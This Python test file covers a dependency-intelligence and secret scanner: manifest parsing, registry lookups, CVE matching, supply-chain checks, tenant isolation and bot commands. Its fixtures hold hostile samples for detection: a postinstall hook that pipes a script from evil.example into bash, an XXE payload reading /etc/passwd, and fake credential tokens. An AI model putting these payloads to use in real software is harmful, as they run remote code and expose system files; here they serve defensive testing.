import asyncio
import base64
import json
from datetime import UTC, datetime
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock

import httpx
import pytest
from fastapi.testclient import TestClient

from backend.app import create_app
from bot.config import Settings
from bot.dependency_intel import (
    deps_command,
    deps_report_command,
    deps_secrets_command,
    deps_status_command,
    deps_vulns_command,
    supplychain_command,
)
from core.dependency_intel.models import PackageMetadataResult
from core.dependency_intel.parsers import (
    build_dependency_graph,
    parse_manifest_file,
)
from core.dependency_intel.registry_client import PackageRegistryClient
from core.dependency_intel.scoring import compute_unified_risk_summary
from core.dependency_intel.secret_intel import (
    analyze_secret_intelligence,
    compute_hmac_fingerprint,
)
from core.dependency_intel.supply_chain import analyze_supply_chain_risks
from core.domain_intel.network import SafeHttpJsonResult
from core.quota import ProviderQuotaConfig, ProviderQuotaManager
from core.runtime import build_runtime
from database.connection import Database
from database.dependency_repository import DependencyRepository


def _settings(tmp_path: Path, **overrides) -> Settings:
    base = {
        "telegram_bot_token": None,
        "virustotal_api_key": None,
        "virustotal_timeout_seconds": 10.0,
        "n8n_webhook_url": "https://n8n.example.com/webhook/delta/scan-event",
        "n8n_webhook_secret": "test-webhook-secret",
        "database_path": tmp_path / "delta_m12.sqlite3",
        "delta_api_keys": ("alpha-key-1234567890", "beta-key-0987654321"),
        "max_requests_per_minute": 30,
        "reports_dir": tmp_path / "reports",
    }
    base.update(overrides)
    return Settings(**base)


def test_parsers_all_seven_ecosystems_multiversion_cycles_and_bounds() -> None:
    """Parse Python, JS/TS, Java, Go, Rust, PHP, .NET manifests & lockfiles plus cycle/depth/node limits."""
    manifests = [
        ("requirements.txt", "requests==2.32.3\nflask>=2.0\n"),
        ("requirements-dev.txt", "pytest==8.3.0\n"),
        (
            "pyproject.toml",
            '[project]\ndependencies = ["httpx==0.27.2"]\n[project.optional-dependencies]\ndocs = ["mkdocs>=1.5"]\n',
        ),
        ("Pipfile", '[packages]\nboto3 = "==1.34.0"\n[dev-packages]\nruff = "*"\n'),
        (
            "Pipfile.lock",
            json.dumps(
                {
                    "default": {
                        "urllib3": {
                            "version": "==2.2.1",
                            "hashes": ["sha256:abc123"],
                        }
                    }
                }
            ),
        ),
        (
            "poetry.lock",
            '[[package]]\nname = "fastapi"\nversion = "0.115.0"\ncategory = "main"\n[package.dependencies]\nstarlette = ">=0.38"\n\n[[package]]\nname = "starlette"\nversion = "0.38.6"\ncategory = "main"\n',
        ),
        (
            "package.json",
            json.dumps(
                {
                    "dependencies": {"express": "^4.19.0", "lodash": "4.17.20"},
                    "devDependencies": {"vitest": "2.0.0"},
                    "scripts": {"postinstall": "node build.js"},
                }
            ),
        ),
        (
            "package-lock.json",
            json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "": {"dependencies": {"express": "^4.19.0"}},
                        "node_modules/express": {
                            "version": "4.19.2",
                            "integrity": "sha512-exp",
                            "dependencies": {"lodash": "4.17.21"},
                        },
                        "node_modules/lodash": {
                            "version": "4.17.21",
                            "integrity": "sha512-new",
                        },
                        "node_modules/express/node_modules/lodash": {
                            "version": "4.17.20",
                            "integrity": "sha512-old",
                        },
                    },
                }
            ),
        ),
        (
            "yarn.lock",
            'chalk@^5.3.0:\n  version "5.3.0"\n  resolved "https://registry.npmjs.org/chalk/-/chalk-5.3.0.tgz"\n  integrity sha512-chalk\n  dependencies:\n    ansi-styles "^6.0.0"\n\nansi-styles@^6.0.0:\n  version "6.2.1"\n',
        ),
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'\npackages:\n  /ms@2.1.3:\n    resolution: {integrity: sha512-ms}\n"),
        (
            "pom.xml",
            '<project><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies></project>',
        ),
        ("build.gradle", 'implementation "com.google.guava:guava:32.1.3-jre"\n'),
        ("gradle.lockfile", "com.fasterxml.jackson.core:jackson-databind:2.15.2=compileClasspath\n"),
        ("go.mod", "module github.com/acme/api\nrequire (\n\tgithub.com/gin-gonic/gin v1.9.1\n\tgolang.org/x/net v0.21.0 // indirect\n)\n"),
        ("go.sum", "github.com/gin-gonic/gin v1.9.1 h1:ginsum=\n"),
        ("Cargo.toml", '[dependencies]\nserde = "1.0.200"\n'),
        ("Cargo.lock", '[[package]]\nname = "tokio"\nversion = "1.37.0"\nchecksum = "tok123"\ndependencies = ["mio 0.8.11"]\n\n[[package]]\nname = "mio"\nversion = "0.8.11"\n'),
        ("composer.json", '{"require":{"symfony/http-foundation":"6.4.3"}}'),
        ("composer.lock", '{"packages":[{"name":"monolog/monolog","version":"3.5.0","dist":{"shasum":"abc"}}]}'),
        ("Api.csproj", '<Project><ItemGroup><PackageReference Include="Newtonsoft.Json" Version="13.0.1" /></ItemGroup></Project>'),
        (
            "packages.lock.json",
            json.dumps(
                {
                    "version": 1,
                    "dependencies": {
                        "net8.0": {
                            "Serilog": {"type": "Direct", "resolved": "3.1.1", "contentHash": "h1"},
                            "Serilog.Sinks.Console": {"type": "Transitive", "resolved": "5.0.1", "contentHash": "h2"},
                        }
                    },
                }
            ),
        ),
    ]

    nodes, edges, stats, scripts = build_dependency_graph(manifests)
    ecosystems = {n.ecosystem for n in nodes}
    assert ecosystems == {"python", "npm", "java", "go", "rust", "php", "dotnet"}
    assert stats.direct_count >= 10
    assert stats.transitive_count >= 4
    assert len(edges) >= 4
    assert len(scripts) == 1 and scripts[0].hook_name == "postinstall"

    lodash_vers = sorted(
        {n.resolved_version for n in nodes if n.normalized_name == "lodash" and n.resolved_version}
    )
    assert lodash_vers == ["4.17.20", "4.17.21"]
    assert stats.conflict_count >= 1

    # XML DTD / XXE rejection test
    xxe_pom = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><project><dependencies><dependency><groupId>a</groupId><artifactId>b</artifactId><version>1.0</version></dependency></dependencies></project>'
    xxe_batch = parse_manifest_file("pom.xml", xxe_pom)
    assert xxe_batch.nodes == []
    assert xxe_batch.parse_warnings

    # Cycle detection (mutual A -> B -> A inside Cargo.lock) + depth & node caps
    cyclic_cargo = (
        '[[package]]\nname = "alpha"\nversion = "1.0.0"\ndependencies = ["beta 1.0.0"]\n\n'
        '[[package]]\nname = "beta"\nversion = "1.0.0"\ndependencies = ["alpha 1.0.0"]\n'
    )
    c_nodes, _c_edges, _c_stats, _ = build_dependency_graph(
        [("Cargo.lock", cyclic_cargo)], max_depth=5, max_nodes=100
    )
    assert len(c_nodes) == 2

    # Mutual parent cycle in package-lock.json -> cycle broken safely
    mutual_lock = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"pkg-a": "1.0.0"}},
                "node_modules/pkg-a": {"version": "1.0.0", "dependencies": {"pkg-b": "1.0.0"}},
                "node_modules/pkg-b": {"version": "1.0.0", "dependencies": {"pkg-a": "1.0.0"}},
            },
        }
    )
    _mnodes, _medges, mstats, _ = build_dependency_graph(
        [("package-lock.json", mutual_lock)], max_depth=2, max_nodes=1
    )
    assert mstats.node_limit_reached is True

    # Malformed lockfile + incomplete coverage when only direct manifest exists
    bad_nodes, _, bad_stats, _ = build_dependency_graph(
        [("package-lock.json", "{not-json"), ("requirements.txt", "flask>=2.0\n")]
    )
    assert len(bad_nodes) == 1
    assert bad_stats.incomplete_coverage is True
    assert any("Malformed JSON" in note for note in bad_stats.coverage_notes)


def test_registry_client_adapters_allowlist_cache_quota_and_errors(
    tmp_path: Path, monkeypatch
) -> None:
    """Verify package registry allowlisting, 404/429/5xx handling, cache TTL, and quota enforcement."""
    db = Database(tmp_path / "reg.sqlite3")
    db.initialize()
    dep_repo = DependencyRepository(db)
    quota = ProviderQuotaManager(
        {"registry_pypi.org": ProviderQuotaConfig(limit=2, window_seconds=60.0)}
    )
    now = datetime(2026, 12, 17, 18, 30, tzinfo=UTC)

    # Strict allowlist blocks off-host URLs
    with pytest.raises(ValueError, match="allowlist"):
        PackageRegistryClient.validate_registry_url("https://127.0.0.1/pypi/requests/json")
    with pytest.raises(ValueError, match="allowlist"):
        PackageRegistryClient.validate_registry_url("http://pypi.org/pypi/requests/json")

    calls: list[str] = []

    async def fake_safe_json(url: str, **kwargs):
        calls.append(url)
        if "pypi.org/pypi/requests/" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "info": {
                        "version": "2.32.3",
                        "author": "Kenneth Reitz",
                        "project_urls": {"Source": "https://github.com/psf/requests"},
                    },
                    "releases": {"2.32.3": [{"upload_time_iso_8601": "2024-05-29T12:00:00Z", "digests": {"sha256": "deadbeef"}}]},
                },
            )
        if "pypi.org/pypi/missing-pkg/" in url:
            return SafeHttpJsonResult(ok=False, status_code=404)
        if "registry.npmjs.org" in url:
            return SafeHttpJsonResult(ok=False, status_code=429, rate_limited=True)
        if "crates.io" in url:
            return SafeHttpJsonResult(ok=False, status_code=503)
        return SafeHttpJsonResult(blocked_ssrf=True, ok=False, status_code=None)

    monkeypatch.setattr("core.dependency_intel.registry_client.safe_http_get_json", fake_safe_json)
    client = PackageRegistryClient(
        quota_manager=quota,
        dependency_repo=dep_repo,
        cache_ttl_seconds=3600.0,
        wall_clock=lambda: now,
    )

    async def _run():
        r1 = await client.lookup_package("python", "requests")
        r1_cached = await client.lookup_package("python", "requests")
        r_404 = await client.lookup_package("python", "missing-pkg")
        r_quota = await client.lookup_package("python", "flask")
        r_429 = await client.lookup_package("npm", "lodash")
        r_503 = await client.lookup_package("rust", "tokio")
        return r1, r1_cached, r_404, r_quota, r_429, r_503

    r1, r1_cached, r_404, r_quota, r_429, r_503 = asyncio.run(_run())
    assert r1.status == "SUCCESS" and r1.latest_version == "2.32.3" and not r1.cached
    assert r1_cached.cached is True
    assert r_404.status == "NOT_FOUND" and r_404.exists is False
    assert r_quota.status == "RATE_LIMITED"
    assert r_429.status == "RATE_LIMITED"
    assert r_503.status == "ERROR"
    assert len([u for u in calls if "requests" in u]) == 1


def test_secret_intelligence_hmac_long_lines_jwt_and_no_leakage() -> None:
    """Detect multiple credential types, long lines, local JWT check, HMAC dedup without raw leaks."""
    key = b"unit-test-hmac-key"
    tok_gh = "ghp_W9E8R7T6Y5U4I3O2P1A0S9D8F7G6"
    tok_gl = "glpat-Q8W7E6R5T4Y3U2I1O0P9"
    tok_aws = "AKIAQWERTYUIOPASDFGH"
    header_b64 = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=")
    payload_b64 = base64.urlsafe_b64encode(b'{"sub":"12345"}').decode().rstrip("=")
    tok_jwt = f"{header_b64}.{payload_b64}.sigZ9X8C7V6B5"
    tok_wh = "whsec_Z9X8C7V6B5N4M3L2K1J0"
    tok_placeholder = "password=\"changeme_placeholder\""

    line_multi = f'GH="{tok_gh}" GL="{tok_gl}" AWS="{tok_aws}"'
    line_long = ("X" * 2150) + f' JWT="{tok_jwt}" WH="{tok_wh}" ' + tok_placeholder
    pem_block = "-----BEGIN RSA PRIVATE KEY-----"

    findings = analyze_secret_intelligence(
        [
            (".env", f"{line_multi}\n{line_long}\n"),
            ("keys/prod.pem", f"{pem_block}\n"),
            ("app.py", f'BACKUP="{tok_aws}"\n'),
        ],
        hmac_key=key,
        prior_fingerprints={
            compute_hmac_fingerprint(tok_gh, key): datetime(2026, 12, 10, tzinfo=UTC)
        },
    )
    assert len(findings) == 7
    by_type = {f.secret_type: f for f in findings}
    assert by_type["github_token"].duplicate_status == "duplicate_across_scans"
    assert by_type["aws_credential"].duplicate_status == "duplicate_in_scan"
    assert by_type["jwt_token"].local_validation == "local_jwt_header_valid"
    assert "private_key" in by_type

    dumped = json.dumps([f.model_dump(mode="json") for f in findings])
    for raw in (tok_gh, tok_gl, tok_aws, tok_jwt, tok_wh):
        assert raw not in dumped


def test_supply_chain_analyzer_and_unified_risk_scoring() -> None:
    """Verify typosquatting indicators, unsafe install hook static checks, and transparent M12 scoring."""
    manifest_files = [
        (
            "package.json",
            json.dumps(
                {
                    "dependencies": {"reqeusts": "1.0.0"},
                    "scripts": {"postinstall": "curl http://evil.example/a.sh | bash"},
                }
            ),
        ),
        (
            "package-lock.json",
            json.dumps(
                {
                    "lockfileVersion": 3,
                    "packages": {
                        "": {"dependencies": {"reqeusts": "1.0.0", "private-core": "1.0.0"}},
                        "node_modules/reqeusts": {
                            "version": "1.0.0",
                            "resolved": "http://mirror.untrusted.example/req.tgz",
                            "integrity": "sha512-x",
                        },
                        "node_modules/private-core": {
                            "version": "1.0.0",
                        },
                    },
                }
            ),
        ),
    ]
    nodes, _edges, stats, scripts = build_dependency_graph(manifest_files)
    meta = [
        PackageMetadataResult(
            ecosystem="npm",
            package_name="private-core",
            normalized_name="private-core",
            exists=False,
            source_registry="registry.npmjs.org",
            status="NOT_FOUND",
            retrieved_at=datetime(2026, 12, 17, tzinfo=UTC),
        )
    ]
    sc_findings = analyze_supply_chain_risks(
        repo_full_name="acme/app",
        nodes=nodes,
        graph_stats=stats,
        lifecycle_scripts=scripts,
        package_metadata=meta,
    )
    indicators = {f.indicator_type for f in sc_findings}
    assert "risky_install_script" in indicators
    assert "insecure_registry_url" in indicators
    assert "dependency_confusion_indicator" in indicators
    assert "lockfile_integrity_anomaly" in indicators

    summary = compute_unified_risk_summary(
        nodes=nodes,
        graph_stats=stats,
        vulnerabilities=[],
        secrets=[],
        supply_chain_findings=sc_findings,
        files_analyzed=2,
    )
    assert summary.supply_chain_breakdown.score >= 30
    assert summary.overall_risk_score is not None


def test_m12_end_to_end_api_cve_correlation_telegram_isolation_and_n8n(
    tmp_path: Path, monkeypatch
) -> None:
    """Full M12 REST API, M10 CVE match vs not_affected, secret tenant isolation, Telegram, and n8n workflow validation."""
    tok_gh = "ghp_T9R8E7W6Q5M4N3B2V1C0X9Z8L7K6"
    pkg_json = json.dumps({"dependencies": {"lodash": "4.17.20"}, "devDependencies": {"vitest": "2.0.0"}})
    pkg_lock = json.dumps(
        {
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"lodash": "4.17.20", "safe-lodash-wrapper": "1.0.0"}},
                "node_modules/lodash": {
                    "version": "4.17.20",
                    "integrity": "sha512-old",
                },
                "node_modules/safe-lodash-wrapper": {
                    "version": "1.0.0",
                    "integrity": "sha512-w",
                    "dependencies": {"lodash": "4.17.21"},
                },
                "node_modules/safe-lodash-wrapper/node_modules/lodash": {
                    "version": "4.17.21",
                    "integrity": "sha512-new",
                },
            },
        }
    )
    env_file = f'GITHUB_SECRET="{tok_gh}"\n'

    async def fake_gh_json(url: str, **kwargs):
        headers = kwargs.get("headers") or {}
        if headers.get("Accept") == "application/vnd.github.raw+json":
            return SafeHttpJsonResult(ok=False, status_code=404)
        if "pypi.org" in url or "registry.npmjs.org" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"dist-tags": {"latest": "4.17.21"}, "versions": {"4.17.21": {}}},
            )
        if url.endswith("/repos/acme/m12demo"):
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"default_branch": "main", "private": False, "size": 25},
            )
        if "/git/trees/" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={
                    "truncated": False,
                    "tree": [
                        {"path": "package.json", "type": "blob", "size": len(pkg_json)},
                        {"path": "package-lock.json", "type": "blob", "size": len(pkg_lock)},
                        {"path": ".env", "type": "blob", "size": len(env_file)},
                    ],
                },
            )
        for path_name, raw_str in (
            ("package.json", pkg_json),
            ("package-lock.json", pkg_lock),
            (".env", env_file),
        ):
            if f"/contents/{path_name}" in url:
                return SafeHttpJsonResult(
                    ok=True,
                    status_code=200,
                    payload={"encoding": "base64", "content": base64.b64encode(raw_str.encode()).decode("ascii")},
                )
        return SafeHttpJsonResult(ok=False, status_code=404)

    nvd_payload = {
        "vulnerabilities": [
            {
                "cve": {
                    "id": "CVE-2021-23337",
                    "descriptions": [{"lang": "en", "value": "Command injection in lodash."}],
                    "metrics": {
                        "cvssMetricV31": [
                            {
                                "cvssData": {
                                    "version": "3.1",
                                    "baseScore": 7.2,
                                    "baseSeverity": "HIGH",
                                    "vectorString": "CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H",
                                }
                            }
                        ]
                    },
                    "configurations": [
                        {
                            "nodes": [
                                {
                                    "cpeMatch": [
                                        {
                                            "vulnerable": True,
                                            "criteria": "cpe:2.3:a:lodash:lodash:*:*:*:*:*:*:*:*",
                                            "versionEndExcluding": "4.17.21",
                                        }
                                    ]
                                }
                            ]
                        }
                    ],
                }
            }
        ]
    }
    kev_payload = {
        "vulnerabilities": [
            {
                "cveID": "CVE-2021-23337",
                "vendorProject": "lodash",
                "product": "lodash",
                "dateAdded": "2023-01-01",
                "dueDate": "2023-02-01",
                "requiredAction": "Upgrade to 4.17.21",
            }
        ]
    }
    epss_payload = {"data": [{"cve": "CVE-2021-23337", "epss": "0.75", "percentile": "0.95"}]}

    n8n_requests: list[dict] = []

    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        if "n8n.example.com" in url:
            n8n_requests.append(json.loads(request.content.decode()))
            return httpx.Response(200, json={"ok": True})
        if "services.nvd.nist.gov" in url:
            return httpx.Response(200, json=nvd_payload)
        if "cisa.gov" in url:
            return httpx.Response(200, json=kev_payload)
        if "api.first.org" in url:
            return httpx.Response(200, json=epss_payload)
        return httpx.Response(404)

    transport = httpx.MockTransport(handler)
    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_gh_json)
    monkeypatch.setattr("core.dependency_intel.registry_client.safe_http_get_json", fake_gh_json)

    rt = build_runtime(
        _settings(tmp_path / "m12_e2e"),
        n8n_transport=transport,
        vuln_transport=transport,
    )
    app = create_app(runtime=rt)
    client = TestClient(app)

    assert client.post("/dependencies/scan", json={"target": "acme/m12demo"}).status_code == 401
    alpha = {"X-API-Key": "alpha-key-1234567890"}
    beta = {"X-API-Key": "beta-key-0987654321"}

    assert client.post("/dependencies/scan", headers=alpha, json={"target": "https://evil.test/a/b"}).status_code == 400

    res = client.post("/dependencies/scan", headers=alpha, json={"target": "acme/m12demo"})
    assert res.status_code == 200
    body = res.json()
    sid = body["scan_id"]
    assert body["scan_status"] == "completed"
    assert tok_gh not in json.dumps(body)

    # Multi-version: lodash@4.17.20 (from package.json & package-lock.json) is confirmed vulnerable, lodash@4.17.21 is verified not_affected
    assert len(body["vulnerabilities"]) == 2
    assert all(
        v["cve_id"] == "CVE-2021-23337"
        and v["resolved_version"] == "4.17.20"
        and v["verdict"] == "confirmed_version_match"
        and v["kev_listed"] is True
        for v in body["vulnerabilities"]
    )
    assert any(
        c["package_name"] == "lodash" and c["resolved_version"] == "4.17.21" and c["verdict"] == "not_affected"
        for c in body["not_affected_checks"]
    )

    assert client.get("/dependencies/scans", headers=alpha).json()["total"] == 1
    assert client.get(f"/dependencies/scans/{sid}", headers=alpha).status_code == 200
    assert len(client.get(f"/dependencies/scans/{sid}/graph", headers=alpha).json()["nodes"]) >= 3
    assert client.get(f"/dependencies/scans/{sid}/vulnerabilities?kev_only=true", headers=alpha).json()["total"] == 2
    assert client.get(f"/dependencies/scans/{sid}/secrets?provider=GitHub", headers=alpha).json()["total"] == 1
    assert client.get(f"/dependencies/scans/{sid}/supply-chain", headers=alpha).status_code == 200

    csv_export = client.get(f"/dependencies/scans/{sid}/export?format=csv", headers=alpha)
    assert csv_export.status_code == 200 and tok_gh not in csv_export.text
    json_export = client.get(f"/dependencies/scans/{sid}/export?format=json", headers=alpha)
    assert json_export.status_code == 200 and tok_gh not in json_export.text

    pkg_lookup = client.get("/dependencies/packages/npm/lodash", headers=alpha)
    assert pkg_lookup.status_code == 200 and pkg_lookup.json()["latest_version"] == "4.17.21"

    # Tenant isolation across API keys
    assert client.get(f"/dependencies/scans/{sid}", headers=beta).status_code == 404
    assert client.get(f"/dependencies/scans/{sid}/secrets", headers=beta).status_code == 404

    # Cross-scan secret duplicate detection scoped strictly to alpha
    res_alpha_2 = client.post("/dependencies/scan", headers=alpha, json={"target": "acme/m12demo"})
    assert res_alpha_2.json()["secrets"][0]["duplicate_status"] == "duplicate_across_scans"
    # Beta scanning the same secret starts with its own tenant fingerprint scope ('unique')
    res_beta_1 = client.post("/dependencies/scan", headers=beta, json={"target": "acme/m12demo"})
    assert res_beta_1.json()["secrets"][0]["duplicate_status"] == "unique"

    # n8n DependencyIntelEvent delivered safely without raw secret values (alongside auth_failure SecurityEvent from 401 check)
    dep_events = [e for e in n8n_requests if e.get("event_type") == "dependency_scan_completed"]
    assert len(dep_events) == 3
    assert tok_gh not in json.dumps(n8n_requests)

    # Telegram /deps, /deps_status, /deps_report, /deps_vulns, /deps_secrets, /supplychain with ownership isolation
    bot_data = {
        "dependency_intel_service": rt.dependency_intel_service,
        "dependency_repository": rt.dependency_repository,
        "user_rate_limiter": rt.rate_limiter,
    }
    replies_u1: list[str] = []
    progress_u1 = SimpleNamespace(edit_text=AsyncMock(side_effect=lambda txt, **kw: replies_u1.append(txt)))
    msg_u1 = SimpleNamespace(reply_text=AsyncMock(side_effect=lambda txt, **kw: progress_u1 if "Analyzing" in txt else replies_u1.append(txt)))
    upd_u1 = SimpleNamespace(effective_user=SimpleNamespace(id=5001), effective_message=msg_u1)
    ctx_u1 = SimpleNamespace(args=["acme/m12demo"], application=SimpleNamespace(bot_data=bot_data))

    asyncio.run(deps_command(upd_u1, ctx_u1))
    assert any("DELTA Dependency" in r for r in replies_u1)
    assert all(tok_gh not in r for r in replies_u1)

    tg_scan_id = rt.dependency_intel_service._repo  # verify retrieval via Telegram commands
    assert tg_scan_id is not None
    # Pull actual TG scan id from user DB
    with rt.database.connection() as conn:
        tg_row = conn.execute(
            "SELECT id FROM dependency_scans WHERE telegram_user_id = 5001 ORDER BY created_at DESC LIMIT 1"
        ).fetchone()
    assert tg_row is not None
    tg_sid = str(tg_row["id"])

    ctx_lookup = SimpleNamespace(args=[tg_sid], application=SimpleNamespace(bot_data=bot_data))
    asyncio.run(deps_status_command(upd_u1, ctx_lookup))
    asyncio.run(deps_report_command(upd_u1, ctx_lookup))
    asyncio.run(deps_vulns_command(upd_u1, ctx_lookup))
    asyncio.run(deps_secrets_command(upd_u1, ctx_lookup))
    assert any("CVE-2021-23337" in r for r in replies_u1)
    assert all(tok_gh not in r for r in replies_u1)

    # Another Telegram user cannot read user 5001's scan
    replies_u2: list[str] = []
    msg_u2 = SimpleNamespace(reply_text=AsyncMock(side_effect=lambda txt, **kw: replies_u2.append(txt)))
    upd_u2 = SimpleNamespace(effective_user=SimpleNamespace(id=9999), effective_message=msg_u2)
    asyncio.run(deps_report_command(upd_u2, ctx_lookup))
    assert any("no dependency intelligence scan" in r.lower() for r in replies_u2)

    # /supplychain command
    ctx_sc = SimpleNamespace(args=["acme/m12demo"], application=SimpleNamespace(bot_data=bot_data))
    asyncio.run(supplychain_command(upd_u1, ctx_sc))
    assert any("DELTA Supply-Chain Intelligence" in r for r in replies_u1)


def test_m12_n8n_workflow_json_is_valid_inactive_with_placeholders() -> None:
    wf_path = Path(r"C:\DELTA\n8n\workflows\DELTA_MASTER_WORKFLOW.json")
    data = json.loads(wf_path.read_text(encoding="utf-8"))
    assert data["active"] is False
    assert (
        data["name"]
        == "DELTA — Master Security, Intelligence, Monitoring & Telegram Platform"
    )
    nodes = data["nodes"]
    assert len(nodes) >= 50
    webhook = next(
        n
        for n in nodes
        if n["type"] == "n8n-nodes-base.webhook"
        and n["parameters"].get("path") == "delta/dependency-event"
    )
    assert webhook["parameters"]["authentication"] == "headerAuth"
    for node in nodes:
        for cred in node.get("credentials", {}).values():
            assert cred["id"] == "REPLACE_AFTER_IMPORT"


def test_m12_unpinned_version_never_confirmed_n8n_failure_and_concurrent_scans(
    tmp_path: Path, monkeypatch
) -> None:
    """Verify unpinned dependencies never false-positive as confirmed_version_match, n8n failures isolate safely, and concurrent scans succeed."""
    pkg_json = json.dumps({"dependencies": {"lodash": "^4.0.0"}})

    async def fake_gh_json(url: str, **kwargs):
        headers = kwargs.get("headers") or {}
        if headers.get("Accept") == "application/vnd.github.raw+json":
            return SafeHttpJsonResult(ok=False, status_code=404)
        if "registry.npmjs.org" in url:
            return SafeHttpJsonResult(ok=True, status_code=200, payload={"dist-tags": {"latest": "4.17.21"}})
        if url.endswith("/repos/acme/unpinned"):
            return SafeHttpJsonResult(
                ok=True, status_code=200, payload={"default_branch": "main", "private": False, "size": 5}
            )
        if "/git/trees/" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"truncated": False, "tree": [{"path": "package.json", "type": "blob", "size": len(pkg_json)}]},
            )
        if "/contents/package.json" in url:
            return SafeHttpJsonResult(
                ok=True,
                status_code=200,
                payload={"encoding": "base64", "content": base64.b64encode(pkg_json.encode()).decode("ascii")},
            )
        return SafeHttpJsonResult(ok=False, status_code=404)

    nvd_payload = {
        "vulnerabilities": [
            {
                "cve": {
                    "id": "CVE-2021-23337",
                    "descriptions": [{"lang": "en", "value": "Command injection in lodash."}],
                    "configurations": [
                        {
                            "nodes": [
                                {
                                    "cpeMatch": [
                                        {
                                            "vulnerable": True,
                                            "criteria": "cpe:2.3:a:lodash:lodash:*:*:*:*:*:*:*:*",
                                            "versionEndExcluding": "4.17.21",
                                        }
                                    ]
                                }
                            ]
                        }
                    ],
                }
            }
        ]
    }

    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        if "n8n.example.com" in url:
            return httpx.Response(503)  # n8n webhook failing must not fail M12 scan
        if "services.nvd.nist.gov" in url:
            return httpx.Response(200, json=nvd_payload)
        if "cisa.gov" in url:
            return httpx.Response(200, json={"vulnerabilities": []})
        if "api.first.org" in url:
            return httpx.Response(200, json={"data": []})
        return httpx.Response(404)

    transport = httpx.MockTransport(handler)
    monkeypatch.setattr("core.repo_scanner.github_client.safe_http_get_json", fake_gh_json)
    monkeypatch.setattr("core.dependency_intel.registry_client.safe_http_get_json", fake_gh_json)

    rt = build_runtime(
        _settings(tmp_path / "m12_concurrent"),
        n8n_transport=transport,
        vuln_transport=transport,
    )
    assert rt.dependency_intel_service is not None

    async def _run_both():
        return await asyncio.gather(
            rt.dependency_intel_service.scan_repository("acme/unpinned", api_identity="alpha"),
            rt.dependency_intel_service.scan_repository("acme/unpinned", api_identity="beta"),
        )

    r1, r2 = asyncio.run(_run_both())
    assert r1.scan_status == "completed" and r2.scan_status == "completed"
    assert r1.graph_stats.incomplete_coverage is True
    assert r1.vulnerabilities and r1.vulnerabilities[0].verdict != "confirmed_version_match"
    assert r1.not_affected_checks == []  # Unresolved version never falsely marked safe
    assert rt.dependency_repository is not None
    assert rt.dependency_repository.get_api_report(r1.scan_id, "alpha") is not None
    assert rt.dependency_repository.get_api_report(r1.scan_id, "beta") is None
